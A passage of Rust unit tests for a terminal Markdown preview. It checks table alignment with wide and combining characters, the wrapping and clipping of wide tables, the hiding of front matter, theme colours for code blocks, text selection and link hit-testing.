        assert!(
            seams.iter().all(|(_, col)| *col == seams[0].1),
            "every row's seam must sit on the same screen column: {seams:#?}"
        );
        let widths: Vec<usize> = seams.iter().map(|(t, _)| cells(t)).collect();
        assert!(
            widths.iter().all(|w| *w == widths[0]),
            "every row must end on the same column: {seams:#?}"
        );
    }

    #[test]
    fn a_wide_character_cell_is_padded_by_screen_cells() {
        // #861, read off the rendered text alone: `食費 (food)` is nine
        // characters but eleven cells, so its column is eleven cells wide
        // and every shorter cell is padded out to it.
        let lines =
            render("| category | amount |\n| --- | --- |\n| 食費 (food) | 300 |\n| rent | 1200 |");
        let rows: Vec<String> = lines
            .iter()
            .map(text_of)
            .filter(|t| t.contains('\u{2502}'))
            .collect();
        assert_eq!(
            rows,
            [
                "category    \u{2502} amount",
                "食費 (food) \u{2502} 300   ",
                "rent        \u{2502} 1200  ",
            ]
        );
    }

    #[test]
    fn a_combining_mark_takes_no_cell_in_a_table() {
        // #861 guard, the other way round from a wide character: `café`
        // spelled with a combining accent is five characters but four
        // cells, and must not be padded as five.
        let lines = render("| name | n |\n| --- | --- |\n| cafe\u{301} | 1 |\n| tea | 2 |");
        let rows: Vec<String> = lines
            .iter()
            .map(text_of)
            .filter(|t| t.contains('\u{2502}'))
            .collect();
        assert_eq!(
            rows,
            [
                "name \u{2502} n",
                "cafe\u{301} \u{2502} 1",
                "tea  \u{2502} 2",
            ]
        );
    }

    #[test]
    fn a_missing_cell_in_an_aligned_column_is_blank_padding() {
        // #861 guard: a row that stops short leaves a blank cell as wide as
        // its column, whatever the column's alignment, so the seams of the
        // rows below do not move.
        let lines = render("| a | b |\n| --- | ---: |\n| x |\n| yy | 12 |");
        let rows: Vec<String> = lines
            .iter()
            .map(text_of)
            .filter(|t| t.contains('\u{2502}'))
            .collect();
        assert_eq!(rows, ["a  \u{2502}  b", "x  \u{2502}   ", "yy \u{2502} 12"]);
    }

    #[test]
    fn a_tables_alignment_does_not_carry_into_the_next_table() {
        // #861 guard: the delimiter row's alignment belongs to its own
        // table. A plain table after a right-aligned one is left-aligned.
        let lines =
            render("| n |\n| ---: |\n| 1 |\n| 100 |\n\ntext\n\n| m |\n| --- |\n| 1 |\n| 100 |");
        let rows: Vec<String> = lines.iter().map(text_of).collect();
        let ones: Vec<&String> = rows.iter().filter(|r| r.trim() == "1").collect();
        assert_eq!(
            ones,
            ["  1", "1  "],
            "right-aligned in the first table, left in the second: {rows:#?}"
        );
    }

    /// #1056: wide tables fit the preview width by shrinking the widest
    /// columns first, wrapping cell text inside its own column with aligned
    /// `│` seams, drawing the header rule at the fitted width, preserving
    /// inline styles/links inside cells, and clipping with `…` if even
    /// minimum column widths exceed the pane.
    #[test]
    fn wide_table_wraps_inside_cells_and_keeps_seams_aligned() {
        let md = "\
| Requirement | Why |
| --- | --- |
| A fairly long first column cell that sets the column width | A second column with enough words to run past the right edge of the preview pane |
| **Rust** 1.85+ and `cargo` | Builds the binary and runs the [test suite](docs/TEST.md) across platforms |
";
        let mut reg = LangRegistry::new();
        let (lines, _, _, _, links, has_tables) = render_markdown_mapped_at_width(
            md,
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
            Some(80),
        );
        assert!(has_tables);
        let table_rows: Vec<&Line<'static>> = lines
            .iter()
            .filter(|l| {
                let t = text_of(l);
                t.contains('\u{2502}') || t.contains('\u{253c}')
            })
            .collect();
        assert!(
            table_rows.len() > 4,
            "prose cells must wrap into multiple table rows: {table_rows:#?}"
        );
        let seam_col = |t: &str| {
            let at = t
                .find(['\u{2502}', '\u{253c}'])
                .expect("every table line has a seam");
            cells(&t[..at])
        };
        let expected_seam = seam_col(&text_of(table_rows[0]));
        for row in &table_rows {
            let t = text_of(row);
            assert!(
                cells(&t) <= 80,
                "row exceeded 80 cells ({}): {t:?}",
                cells(&t)
            );
            assert_eq!(
                seam_col(&t),
                expected_seam,
                "every row seam must line up at col {expected_seam}: {t:?}"
            );
        }
        // Only one header rule line (`┼`) at the fitted width.
        let rules: Vec<String> = table_rows
            .iter()
            .map(|l| text_of(l))
            .filter(|t| t.contains('\u{253c}'))
            .collect();
        assert_eq!(rules.len(), 1, "single header separator rule: {rules:#?}");
        // Inline styles and links survive inside cells.
        let bold_rust = lines.iter().flat_map(|l| l.spans.iter()).find(|s| {
            s.content.as_ref() == "Rust" && s.style.add_modifier.contains(Modifier::BOLD)
        });
        assert!(bold_rust.is_some(), "bold span preserved in table cell");
        let code_cargo = lines.iter().flat_map(|l| l.spans.iter()).find(|s| {
            s.content.as_ref() == "cargo" && s.style.fg == Some(Theme::default().ui(CODE))
        });
        assert!(code_cargo.is_some(), "code span preserved in table cell");
        assert_eq!(links.links.len(), 1, "link in table cell recorded");
        assert_eq!(links.links[0].dest, "docs/TEST.md");
        assert!(!links.links[0].spans.is_empty());

        // Narrow columns keep their natural width when a single prose column
        // can absorb the shrink (4-column table at 104 cells).
        let four_col = "\
| # | Topic | Question it answers | File |
| --- | --- | --- | --- |
| 01 | Soil | What is in the soil (sand, clay, silt, organic matter, water, air)? Which parts change by season and which stay fixed? | `01-soil.md` |
| 02 | **Weather** | For each month, how much rain falls, how warm is it, and how does that change what we can plant? | `02-weather.md` |
";
        let fitted = render_markdown_to_width(four_col, Theme::default(), &mut reg, 104);
        let fitted_rows: Vec<String> = fitted
            .iter()
            .map(text_of)
            .filter(|t| t.contains('\u{2502}') || t.contains('\u{253c}'))
            .collect();
        assert!(
            fitted_rows.iter().all(|r| cells(r) <= 104),
            "4-column table must fit 104 cells: {fitted_rows:#?}"
        );
        assert!(
            fitted_rows.iter().any(|r| r.contains("02-weather.md")),
            "short File column must stay intact while prose wraps: {fitted_rows:#?}"
        );

        // When even minimum widths exceed the pane, rows clip cleanly with `…`.
        let many_cols = "\
| ColumnOne | ColumnTwo | ColumnThree | ColumnFour | ColumnFive | ColumnSix |
| --- | --- | --- | --- | --- | --- |
| value-one | value-two | value-three | value-four | value-five | value-six |
";
        let clipped = render_markdown_to_width(many_cols, Theme::default(), &mut reg, 30);
        let clipped_rows: Vec<String> = clipped
            .iter()
            .map(text_of)
            .filter(|t| !t.is_empty())
            .collect();
        assert!(
            clipped_rows
                .iter()
                .all(|r| cells(r) <= 30 && r.ends_with('\u{2026}')),
            "oversized multi-column table must clip every row at 30 cells with …: {clipped_rows:#?}"
        );
    }

    #[test]
    fn links_underline_and_rules_draw() {
        let lines = render("see [the docs](https://example.com)\n\n---");
        let link = lines[0]
            .spans
            .iter()
            .find(|s| s.content.as_ref() == "the docs")
            .expect("link text must render");
        assert!(link.style.add_modifier.contains(Modifier::UNDERLINED));
        assert!(all_text(&lines).contains(&"\u{2500}".repeat(RULE_COLS)));
    }

    /// #1385: YAML or TOML front matter is metadata for the site generator,
    /// hidden as VS Code's preview hides it, not a rule, a run-on paragraph
    /// and a setext heading. The body's lines still map to their source for
    /// scroll sync.
    #[test]
    fn front_matter_is_hidden_and_the_body_keeps_its_source_lines() {
        let rule = "\u{2500}".repeat(RULE_COLS);
        let md = "---\ntitle: Release notes\ndate: 2026-10-01\ntags: [a, b]\n---\n\n\
                  Body text.\n\n## What's new\n";
        let mut reg = LangRegistry::new();
        let (lines, _, _, map, _) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        let text = all_text(&lines);
        assert_eq!(text_of(&lines[0]), "Body text.", "{text}");
        assert!(text.contains("What's new"), "{text}");
        for absent in ["title", "2026-10-01", "tags", rule.as_str()] {
            assert!(!text.contains(absent), "{absent:?} rendered: {text}");
        }
        assert_eq!(built_line_for_source(&map, 6), Some(0), "{map:?}");

        let text = all_text(&render(
            "+++\ntitle = \"Hugo\"\ndraft = false\n+++\n\nBody.\n",
        ));
        assert_eq!(text.trim(), "Body.");
    }

    /// #1385 negative: only the first line opens front matter. A `---`
    /// further down is still a rule, and text over one still a heading.
    #[test]
    fn a_later_rule_and_setext_heading_still_render() {
        let rule = "\u{2500}".repeat(RULE_COLS);
        let text = all_text(&render("Intro\n\n---\n\nkey: value\n---\n\nAfter\n"));
        assert!(text.contains(&rule), "{text}");
        assert!(text.contains("key: value"), "{text}");
        assert!(text.contains("After"), "{text}");
        let lines = render("Intro\n\nSetext\n---\n");
        let heading = lines
            .iter()
            .flat_map(|l| l.spans.iter())
            .find(|s| s.content.as_ref() == "Setext")
            .expect("the setext heading renders");
        assert!(heading.style.add_modifier.contains(Modifier::BOLD));
    }

    #[test]
    fn code_block_text_follows_the_theme_palette_not_base16() {
        // A fence in a language the highlighter doesn't know (and any gap the
        // highlighter leaves) must paint the ACTIVE theme's code foreground.
        // The hardcoded Base16 slate left cold-grey code islands inside an
        // otherwise-themed Gruvbox/Dracula preview.
        let theme = *crate::theme::Theme::all()
            .iter()
            .find(|t| t.syntax().fg != crate::theme::SyntaxPalette::BASE16.fg)
            .expect("a bundled theme with a non-Base16 code palette");
        let (r, g, b) = theme.syntax().fg;
        let lines = render_markdown(
            "```notalanguage\nplain code line\n```\n",
            theme,
            &mut LangRegistry::new(),
        );
        let code = lines
            .iter()
            .flat_map(|l| l.spans.iter())
            .find(|s| s.content.as_ref() == "plain code line")
            .expect("the code line must render");
        assert_eq!(
            code.style.fg,
            Some(Color::Rgb(r, g, b)),
            "unhighlighted code must wear the theme's code fg, not Base16 slate"
        );
    }
}

#[cfg(test)]
mod preview_selection_tests {
    use super::*;

    fn preview(rows: &[&str]) -> MarkdownPreview {
        MarkdownPreview {
            lines: Vec::new(),
            scroll: 0,
            built_seq: 0,
            images: Vec::new(),
            anchor_rows: Vec::new(),
            runnables: Vec::new(),
            run_rows: Vec::new(),
            wrap_key: (0, 0),
            last_area: ratatui::layout::Rect::default(),
            rows: rows
                .iter()
                .map(|r| r.chars().map(|c| c.to_string()).collect())
                .collect(),
            selection: None,
            dragging: false,
            notebook: false,
            doc_path: None,
            media: false,
            source_map: Vec::new(),
            row_of_line: Vec::new(),
            scroll_to_source: None,
            links: MdLinks::default(),
            follows: None,
            built_width: None,
            has_tables: false,
            table_source: None,
        }
    }

    /// Issue #215: the rendered Markdown view must be selectable. A drag
    /// within one row copies that span; a multi-row drag keeps the visual
    /// line structure; the selection is direction-agnostic.
    #[test]
    fn selection_text_extracts_the_rendered_rows() {
        let mut p = preview(&["Hello world", "second line", "third line"]);
        // Single row, columns 0..=4 -> "Hello".
        p.selection = Some(((0, 0), (0, 4)));
        assert_eq!(p.selection_text(), "Hello");
        // Multi-row: tail of row 0, all of row 1, head of row 2.
        p.selection = Some(((0, 6), (2, 4)));
        assert_eq!(p.selection_text(), "world\nsecond line\nthird");
        // Dragging upward selects the same span.
        p.selection = Some(((2, 4), (0, 6)));
        assert_eq!(p.selection_text(), "world\nsecond line\nthird");
        // No selection copies nothing.
        p.selection = None;
        assert_eq!(p.selection_text(), "");
        assert!(!p.has_selection());
    }

    /// Review round 1: a plain click (anchor == head) is a caret, not a
    /// selection: nothing tints and nothing copies.
    #[test]
    fn a_zero_area_click_is_not_a_selection() {
        let mut p = preview(&["abcdef"]);
        p.selection = Some(((0, 3), (0, 3)));
        assert!(!p.has_selection(), "a click selects nothing");
        assert!(!p.cell_selected(0, 3), "and tints nothing");
        assert_eq!(p.selection_text(), "", "and copies nothing");
    }

    /// Review round 1: rows are stored per SCREEN COLUMN, so a wide glyph
    /// (which owns one column and leaves an empty continuation cell) is
    /// copied whole and the columns after it still address the right
    /// characters.
    #[test]
    fn wide_glyphs_keep_columns_and_characters_aligned() {
        // Columns:      0     1(cont) 2    3
        let mut p = preview(&[""]);
        p.rows = vec![vec![
            "\u{5e83}".to_string(),
            String::new(),
            "a".to_string(),
            "b".to_string(),
        ]];
        p.selection = Some(((0, 0), (0, 2)));
        assert_eq!(
            p.selection_text(),
            "\u{5e83}a",
            "the wide glyph and the character at column 2 come through"
        );
        p.selection = Some(((0, 2), (0, 3)));
        assert_eq!(
            p.selection_text(),
            "ab",
            "columns after a wide glyph still address their own characters"
        );
    }

    #[test]
    fn cell_selected_marks_exactly_the_dragged_cells() {
        let mut p = preview(&["abcdef", "ghijkl"]);
        p.selection = Some(((0, 2), (1, 1)));
        assert!(!p.cell_selected(0, 1), "before the anchor column");
        assert!(p.cell_selected(0, 2), "the anchor cell");
        assert!(p.cell_selected(0, 5), "to the end of the first row");
        assert!(p.cell_selected(1, 0), "the head row from column 0");
        assert!(p.cell_selected(1, 1), "up to the head column");
        assert!(!p.cell_selected(1, 2), "past the head column");
        assert!(!p.cell_selected(2, 0), "below the selection");
    }

    /// A selection that outlives a rebuild (fewer rows) must not panic or
    /// invent text.
    #[test]
    fn selection_past_the_rendered_rows_is_harmless() {
        let mut p = preview(&["only row"]);
        p.selection = Some(((0, 2), (9, 40)));
        assert_eq!(p.selection_text(), "ly row");
    }

    /// #931: a link keeps its destination and is hit exactly on the cells
    /// that paint it, wrapped and scrolled; headings slug as GitHub's do.
    #[test]
    fn links_hit_where_they_paint_and_headings_slug_like_github() {
        let md =
            "# Usage notes\n\nSee [the setup guide](docs/SETUP.md) and [](x).\n\n## Usage notes!\n";
        let mut reg = LangRegistry::new();
        let (lines, _, _, _, links) =
            render_markdown_mapped(md, Theme::BLACK, &mut reg, None, BlockOutputs::new());
        assert_eq!(
            links.links.len(),
            1,
            "an empty link draws nothing to follow"
        );
        assert_eq!(links.links[0].dest, "docs/SETUP.md");
        let slugs = [
            ("usage-notes".to_string(), 0),
            ("usage-notes-1".to_string(), 4),
        ];
        assert_eq!(links.headings, slugs);
        let mut p = preview(&[]);
        p.last_area = Rect::new(0, 0, 12, 8);
        let mut row = 0;
        for l in &lines {
            p.row_of_line.push(row);
            row += Paragraph::new(l.clone())
                .wrap(Wrap { trim: false })
                .line_count(12)
                .max(1);
        }
        (p.lines, p.links) = (lines, links);
        for scroll in [0, 2] {
            p.scroll = scroll;
            let mut buf = Buffer::empty(p.last_area);
            let para = Paragraph::new(p.lines.clone()).wrap(Wrap { trim: false });
            para.scroll((scroll, 0)).render(p.last_area, &mut buf);
            let hits: Vec<(u16, u16)> = (0..8)
                .flat_map(|y| (0..12).map(move |x| (x, y)))
                .filter(|&(x, y)| p.link_at(x, y) == Some(0))
                .collect();
            let text: String = hits.iter().map(|&c| buf[c].symbol()).collect();
            assert_eq!(text.split_whitespace().collect::<String>(), "thesetupguide");
            assert!(hits.last().unwrap().1 > hits[0].1, "the link wraps");
        }
        assert!(p.scroll_to_heading("Usage-Notes-1"));
        assert_eq!(p.scroll_to_source, Some(4));
        assert!(!p.scroll_to_heading("nope"));
    }
}
